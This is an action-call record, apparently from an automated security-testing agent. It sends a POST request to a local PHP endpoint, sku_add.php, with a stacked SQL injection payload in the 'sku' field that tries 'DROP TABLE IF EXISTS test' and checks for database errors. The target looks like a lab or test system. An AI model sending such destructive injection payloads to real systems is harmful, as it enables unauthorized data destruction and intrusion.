# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, observe if stacked query triggers different response or database error","directly_call_identifier":"probe_sku_add_sqli_stacked","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"sku=test'; DROP TABLE IF EXISTS test; -- -\u0026name=test\u0026description=test","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_add.php"}}
```

